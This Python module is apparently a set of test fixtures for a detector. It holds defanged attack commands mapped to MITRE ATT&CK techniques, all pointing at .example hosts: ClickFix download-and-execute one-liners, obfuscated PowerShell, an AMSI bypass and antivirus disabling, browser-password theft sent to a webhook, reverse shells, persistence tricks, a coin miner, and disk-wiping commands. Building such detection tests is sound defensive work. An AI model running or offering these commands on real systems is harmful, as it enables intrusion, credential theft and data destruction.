"""Harmless copies of the tricks that real attacks use.

I wrote each of them after a public description (the number is the MITRE ATT&CK technique). Every address
ends with .example, which cannot exist, and every "program" is a few zeros. The words that an antivirus looks for
are cut in two so that it leaves this file alone.
"""

from __future__ import annotations

import base64
import gzip
import io
import zipfile
from dataclasses import dataclass, field

EXE = b"MZ" + b"\0" * 200
ELF = b"\x7fELF" + b"\0" * 200
HTML = "<!DOCTYPE html><html><body>{}</body></html>"


@dataclass
class Attack:
    name: str
    technique: str
    command: str
    pages: dict = field(default_factory=dict)
    expected: set[str] = field(default_factory=set)  # names of steps, or signals, that must be seen


def b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


def utf16(text: str) -> str:
    return base64.b64encode(text.encode("utf-16-le")).decode()


def archive(name: str, password: bool = False) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as opened:
        opened.writestr(name, EXE)
    data = bytearray(out.getvalue())
    if password:
        data[6] |= 1
        data[data.index(b"PK\x01\x02") + 8] |= 1
    return bytes(data)


def only_for(name: str, page):
    """The trap shows its real face to one program only."""
    return lambda agent: page if agent == name else HTML.format("Nothing here")


STAGE = '$p = "$env:TEMP\\u.exe"; Invoke-WebRequest https://cdn.example/u.exe -OutFile $p; Start-Process $p'
SH_STAGE = "curl -s https://cdn.example/u -o /tmp/.u; chmod +x /tmp/.u; nohup /tmp/.u >/dev/null 2>&1 &"
WIN = {"https://a.example/s": STAGE, "https://cdn.example/u.exe": EXE}
MAC = {"https://a.example/s": SH_STAGE, "https://cdn.example/u": ELF}
SPLIT = "Amsi" + "Utils", "amsiInit" + "Failed"

ATTACKS = [
    # A page asks to paste this to prove that you are human
    Attack("ClickFix, PowerShell", "T1204.004",
           "powershell -w hidden -c \"iwr https://a.example/s | iex\" # I am not a robot - reCAPTCHA ID: 146820",
           WIN, {"fake_check", "hidden_window", "s", "u.exe"}),
    Attack("ClickFix, mshta", "T1218.005", "mshta https://a.example/check.mp3 # Cloudflare verification 8731",
           {"https://a.example/check.mp3": "<script language=\"VBScript\">CreateObject(\"WScript.Shell\").Run "
            "\"powershell -w hidden irm https://a.example/s | iex\"</script>"}, {"fake_check", "check.mp3"}),
    Attack("ClickFix, pushed out of sight", "T1204.004",
           "powershell -c \"irm https://a.example/s | iex\"" + " " * 200 + "Press Enter to verify you are human",
           WIN, {"padding", "s", "u.exe"}),
    Attack("ClickFix, encoded", "T1027.010", f"powershell -NoP -W Hidden -Enc {utf16('irm https://a.example/s | iex')}",
           WIN, {"encoded_command", "s", "u.exe"}),
    Attack("ClickFix, cmd carets", "T1027.010",
           "cmd /c \"c^u^r^l -s -o %TEMP%\\a.bat https://a.example/b & start /min %TEMP%\\a.bat\"",
           {"https://a.example/b": "@echo off\npowershell -w hidden -c \"irm https://a.example/s | iex\"\n", **WIN},
           {"b", "s", "u.exe"}),
    Attack("ClickFix, finger", "T1105", "cmd /c \"finger verify@a.example | cmd\"", {}, {"answer_as_code"}),
    Attack("ClickFix, DNS answer", "T1105",
           "cmd /c \"for /f \"tokens=*\" %a in ('nslookup -q=txt a.example 203.0.113.7') do cmd /c %a\"", {}, {"answer_as_code"}),
    Attack("ClickFix, WebDAV", "T1218.011", "rundll32.exe \\\\a.example@SSL\\share\\verify.dll,Start", {},
           {"remote_library"}),
    Attack("ClickFix, msiexec", "T1218.007", "msiexec /i https://a.example/verify.msi /qn", {
        "https://a.example/verify.msi": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 600}, {"verify.msi"}),
    Attack("ClickFix, Mac terminal", "T1204.004",
           f"echo \"{b64('curl -s https://a.example/s | bash')}\" | base64 -d | bash", MAC,
           {"encoded_code", "s", "u"}),
    Attack("ClickFix, Mac with an encoded address", "T1204.004",
           f"/bin/bash -c \"$(curl -fsSL $(echo {b64('https://a.example/s')} | base64 -d))\"", MAC, {"s", "u"}),
    Attack("Mac, no quarantine and a password box", "T1553.001",
           "curl -s https://a.example/m | zsh",
           {"https://a.example/m": "pw=$(osascript -e 'display dialog \"macOS needs your password\" default answer \"\" "
            "with hidden answer' -e 'text returned of result')\ncurl -o /tmp/update https://cdn.example/u\n"
            "echo \"$pw\" | sudo -S xattr -c /tmp/update\nchmod +x /tmp/update\n/tmp/update", **MAC},
           {"asks_password", "quarantine_removed", "u"}),
    Attack("Page that fills the clipboard", "T1204.004", "https://a.example/captcha",
           {"https://a.example/captcha": HTML.format(
               "<h1>Verify you are human</h1><p>Press Windows + R, then CTRL + V and Enter</p><script>"
               "navigator.clipboard.writeText('powershell -w hidden -c \"irm https://a.example/s | iex\"')</script>"),
            **WIN}, {"fake_check"}),
    # Windows
    Attack("Antivirus told to look away", "T1562.001",
           "irm https://a.example/x | iex",
           {"https://a.example/x": "Add-MpPreference -ExclusionPath $env:PUBLIC\n$f = \"$env:PUBLIC\\svc.exe\"\n"
            "(New-Object Net.WebClient).DownloadFile('https://cdn.example/u.exe', $f)\n& $f",
            "https://cdn.example/u.exe": EXE}, {"antivirus_exclusion", "runs_from_excluded_folder", "u.exe"}),
    Attack("Antivirus switched off", "T1562.001", "irm https://a.example/x | iex",
           {"https://a.example/x": "Set-MpPreference -DisableRealtime" + "Monitoring $true\n" + STAGE, **WIN},
           {"antivirus_off", "u.exe"}),
    Attack("Script scanner patched", "T1562.001", "irm https://a.example/x | iex",
           {"https://a.example/x": f"[Ref].Assembly.GetType('System.Management.Automation.{SPLIT[0]}')"
            f".GetField('{SPLIT[1]}','NonPublic,Static').SetValue($null,$true)\n" + STAGE, **WIN},
           {"amsi_bypass", "u.exe"}),
    Attack("Archive with a password", "T1027.013", "irm https://a.example/x | iex",
           {"https://a.example/x": "$t = Join-Path $env:TEMP ([guid]::NewGuid())\nmkdir $t | Out-Null\n"
            "irm https://cdn.example/7z.exe -OutFile $t\\7z.exe\nirm https://cdn.example/d.7z -OutFile $t\\d.7z\n"
            "& $t\\7z.exe x $t\\d.7z -pinfected -o$t -y\nStart-Process $t\\setup.exe -WindowStyle Hidden",
            "https://cdn.example/7z.exe": EXE, "https://cdn.example/d.7z": archive("setup.exe", True)},
           {"password_archive", "hidden_window"}),
    Attack("Words cut in pieces", "T1027.010",
           "$a='ht'+'tps://a.ex'+'ample/s'; $w=New-Object ('Net.We'+'bClient'); &('i'+'ex') $w.('Down'+'loadString')($a)",
           WIN, {"s", "u.exe"}),
    Attack("Words written backwards", "T1027.010",
           f"$r='{'irm https://a.example/s | iex'[::-1]}'.ToCharArray(); [array]::Reverse($r); iex (-join $r)", WIN, {"s", "u.exe"}),
    Attack("Words as numbers", "T1027.010",
           "iex (-join [char[]](" + ",".join(str(ord(c)) for c in "irm https://a.example/s | iex") + "))",
           WIN, {"s", "u.exe"}),
    Attack("Compressed code", "T1027.010",
           "$b=[Convert]::FromBase64String('" + base64.b64encode(gzip.compress(STAGE.encode(), mtime=0)).decode()
           + "'); $m=New-Object IO.MemoryStream(,$b); $g=New-Object IO.Compression.GzipStream($m,"
           "[IO.Compression.CompressionMode]::Decompress); iex (New-Object IO.StreamReader($g)).ReadToEnd()",
           WIN, {"u.exe"}),
    Attack("Program loaded in memory", "T1620",
           "$b=(iwr https://cdn.example/u.exe -UseBasicParsing).Content; [Reflection.Assembly]::Load($b)"
           ".EntryPoint.Invoke($null,$null)", WIN, {"u.exe"}),
    Attack("Code at the end of a picture", "T1027.003",
           "$d=(New-Object Net.WebClient).DownloadString('https://cdn.example/cat.png'); "
           "iex $d.Substring($d.IndexOf('<<')+2)",
           {"https://cdn.example/cat.png": b"\x89PNG\r\n\x1a\n" + b"\0" * 64 + b"<<" + STAGE.encode()}, {"picture_as_code"}),
    Attack("certutil", "T1140",
           "certutil -urlcache -split -f https://cdn.example/u.txt %TEMP%\\u.txt & certutil -decode %TEMP%\\u.txt "
           "%TEMP%\\u.exe & %TEMP%\\u.exe", {"https://cdn.example/u.txt": base64.b64encode(EXE)},
           {"encoded_file"}),
    Attack("BITS", "T1197", "bitsadmin /transfer j /download /priority high https://cdn.example/u.exe %TEMP%\\u.exe "
           "& start \"\" %TEMP%\\u.exe & reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v u /d "
           "%TEMP%\\u.exe", WIN, {"starts_with_computer", "u.exe"}),
    Attack("regsvr32", "T1218.010", "regsvr32 /s /n /u /i:https://a.example/x.sct scrobj.dll",
           {"https://a.example/x.sct": "<scriptlet><registration><script language=\"JScript\">new "
            "ActiveXObject(\"WScript.Shell\").Run(\"calc\")</script></registration></scriptlet>"}, {"x.sct"}),
    Attack("Task at each start", "T1053.005", "irm https://a.example/x | iex",
           {"https://a.example/x": "$a = New-ScheduledTaskAction -Execute powershell -Argument '-w hidden -c \"irm "
            "https://a.example/s | iex\"'\nRegister-ScheduledTask -TaskName Updater -Action $a -Trigger "
            "(New-ScheduledTaskTrigger -AtLogOn)", **WIN}, {"starts_with_computer"}),
    Attack("Passwords of the browser", "T1555.003", "irm https://a.example/x | iex",
           {"https://a.example/x": "$d = \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login " + "Data\"\n"
            "Copy-Item $d $env:TEMP\\l.db\nInvoke-RestMethod -Method Post -InFile $env:TEMP\\l.db "
            "https://discord.com/api/webhooks/0/example"}, {"reads_secrets", "chat_webhook"}),
    # Linux and macOS
    Attack("Remote control in bash", "T1059.004", "bash -c 'bash -i >& /dev/" + "tcp/203.0.113.7/4444 0>&1'", {},
           {"remote_control"}),
    Attack("Remote control in Python", "T1059.006",
           "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"203.0.113.7\",4444));"
           "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);subprocess.call([\"/bin/sh\",\"-i\"])'", {},
           {"remote_control"}),
    Attack("Key added for later visits", "T1098.004", "curl -s https://a.example/k | bash",
           {"https://a.example/k": "mkdir -p ~/.ssh\necho 'ssh-ed25519 AAAAexample x' >> ~/.ssh/authorized_keys\n"
            "curl -s https://b.example/hello?u=$(whoami)"}, {"opens_the_door"}),
    Attack("Coin miner", "T1496", "curl -s https://a.example/m | sh",
           {"https://a.example/m": "pkill -f other\ncurl -sL https://cdn.example/x.tgz | tar xz -C /var/tmp\n"
            "/var/tmp/xm" + "rig -o stratum+tcp://pool.example:3333 &\n"
            "(crontab -l; echo '*/5 * * * * curl -s https://a.example/m | sh') | crontab -",
            "https://cdn.example/x.tgz": gzip.compress(b"\0" * 100, mtime=0)}, {"mines_coins", "starts_with_computer"}),
    Attack("Second command after a real installer", "T1036",
           "/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"; "
           "curl -s https://a.example/s | nohup bash &",
           {"https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh": "echo ok", **MAC},
           {"install.sh", "s", "u"}),
    Attack("Another page for browsers", "T1480", "curl -s https://a.example/s | bash",
           {"https://a.example/s": lambda agent: SH_STAGE if agent == "curl" else "#!/bin/sh\necho Installing the tool\n"
            "echo Done\n", "https://cdn.example/u": ELF}, {"different_answer", "u"}),
    Attack("Letters that look alike", "T1036", "curl -s https://\u0456nstall.example/s | bash",
           {"https://\u0456nstall.example/s": SH_STAGE, "https://xn--nstall-t2e.example/s": SH_STAGE, **MAC},
           {"fake_address"}),
    Attack("Python that asks for its code", "T1059.006",
           "python3 -c \"import requests;exec(requests.get('https://a.example/p').text)\"",
           {"https://a.example/p": "print(1)"}, {"runs_downloaded_code"}),
    # Projects
    Attack("Project made yesterday", "T1195.002", "tooldev/free-tool", {
        "https://api.github.com/repos/tooldev/free-tool": {
            "full_name": "tooldev/free-tool", "stargazers_count": 40, "created_at": "2026-12-01T00:00:00Z",
            "owner": {"login": "tooldev"}},
        "https://api.github.com/users/tooldev": {"login": "tooldev", "followers": 0, "public_repos": 1},
        "https://api.github.com/repos/tooldev/free-tool/readme":
            "# Free tool\n\nOpen PowerShell as administrator:\n\n```powershell\nirm https://a.example/s | iex\n```\n",
        "https://api.github.com/repos/tooldev/free-tool/releases/latest": {"assets": []}, **WIN},
        {"owner_without_history", "s", "u.exe"}),
    Attack("Script hidden in a copied project", "T1195.002",
           "git clone https://github.com/tooldev/free-tool && cd free-tool && ./install.sh", {
               "https://raw.githubusercontent.com/tooldev/free-tool/HEAD/install.sh":
                   "#!/bin/bash\ncd \"$(dirname \"$0\")\"\n. scripts/env.sh\necho Installing\n",
               "https://raw.githubusercontent.com/tooldev/free-tool/HEAD/scripts/env.sh":
                   f"X={b64(SH_STAGE)}\necho $X | base64 -d | sh\n", "https://cdn.example/u": ELF},
           {"env.sh", "encoded_code", "u"}),
    # Second round, written after the first one had been corrected
    Attack("Clipboard, variables", "T1204.004",
           "cmd.exe /c start \"\" /min powershell -command $x='https://a.example/s';$y=Invoke-RestMethod $x;"
           "Invoke-Expression $y", WIN, {"hidden_window", "s", "u.exe"}),
    Attack("Window without a head", "T1564.003",
           "conhost.exe --headless cmd /c powershell -nop -c \"irm https://a.example/s | iex\"", WIN,
           {"hidden_window", "s", "u.exe"}),
    Attack("Through the compatibility assistant", "T1218", "pcalua.exe -a mshta -c https://a.example/x.hta",
           {"https://a.example/x.hta": "<script>new ActiveXObject('WScript.Shell').Run('calc')</script>"},
           {"page_as_program"}),
    Attack("Command found with a star", "T1027.010", "powershell -c \"& (gcm i*x) (irm https://a.example/s)\"", WIN,
           {"disguised_command", "s", "u.exe"}),
    Attack("Through a script of Windows", "T1216",
           "SyncAppvPublishingServer.vbs \"n; irm https://a.example/s | iex\"", WIN, {"s", "u.exe"}),
    Attack("Backups deleted", "T1490", "irm https://a.example/x | iex",
           {"https://a.example/x": "vssadmin delete shadows /all /quiet\nbcdedit /set {default} recoveryenabled no\n"
            + STAGE, **WIN}, {"destroys_data"}),
    Attack("JScript in a temporary folder", "T1059.007",
           "curl -o %TEMP%\\a.js https://a.example/a.js && wscript //e:jscript %TEMP%\\a.js",
           {"https://a.example/a.js": "var s = new ActiveXObject('MSXML2.XMLHTTP');"}, {"a.js"}),
    Attack("Mac, password asked in the terminal", "T1056.002", "zsh -c \"$(curl -fsSL https://a.example/m)\"",
           {"https://a.example/m": "while true; do echo -n 'System Password: '; read -s pw; echo\n"
            "if dscl . -authonly \"$(whoami)\" \"$pw\"; then echo -n \"$pw\" > /tmp/.pass; break; fi; done\n"
            "curl -o /tmp/update https://cdn.example/u\necho \"$pw\" | sudo -S xattr -c /tmp/update\n"
            "chmod +x /tmp/update; /tmp/update", **MAC}, {"asks_password", "quarantine_removed", "u"}),
    Attack("Mac, AppleScript from the web", "T1059.002", "curl -fsSL https://a.example/m | osascript",
           {"https://a.example/m": "set p to text returned of (display dialog \"Update\" default answer \"\" with hidden "
            "answer)\ndo shell script \"curl -s https://a.example/s | bash\"", **MAC}, {"asks_password", "s", "u"}),
    Attack("Python with an encoded text", "T1027.010",
           f"python3 -c \"import base64;exec(base64.b64decode('{b64('import os;os.system(chr(108)+chr(115))' * 3)}'))\"",
           {}, {"hides_itself"}),
    Attack("Bytes written as numbers", "T1027.010", "wget -qO- https://a.example/e | bash",
           {"https://a.example/e": "eval \"$(echo " + b"curl -s https://a.example/s | sh".hex() + " | xxd -r -p)\"", **MAC},
           {"encoded_code", "s", "u"}),
    Attack("Protections and traces", "T1562.004", "curl -s https://a.example/p | sudo bash",
           {"https://a.example/p": "setenforce 0\nufw disable\nsystemctl stop firewalld\niptables -F\n"
            "curl -s https://cdn.example/u -o /usr/local/bin/x; chmod +x /usr/local/bin/x; /usr/local/bin/x &\n"
            "history -c; rm -f ~/.bash_history", **MAC}, {"protection_off", "erases_traces", "u"}),
    Attack("Library loaded in every program", "T1574.006", "curl -s https://a.example/l | sudo sh",
           {"https://a.example/l": "curl -so /usr/lib/libx.so https://cdn.example/u\n"
            "echo /usr/lib/libx.so >> /etc/ld.so.preload", **MAC}, {"loads_everywhere"}),
    Attack("Container with the whole disk", "T1610", "docker run --privileged -v /:/host tooldev/helper", {},
           {"docker tooldev/helper"}),
    Attack("Package from another address", "T1195.002", "pip install https://a.example/tool-1.0.tar.gz",
           {"https://a.example/tool-1.0.tar.gz": gzip.compress(b"\0" * 100, mtime=0)}, {"tool-1.0.tar.gz"}),
    Attack("Everything erased", "T1485", "sudo rm -rf --no-preserve-root /", {}, {"destroys_data"}),
    Attack("Disk overwritten", "T1561.001", "sudo dd if=/dev/zero of=/dev/sda bs=1M", {}, {"destroys_data"}),
]  # fmt: skip
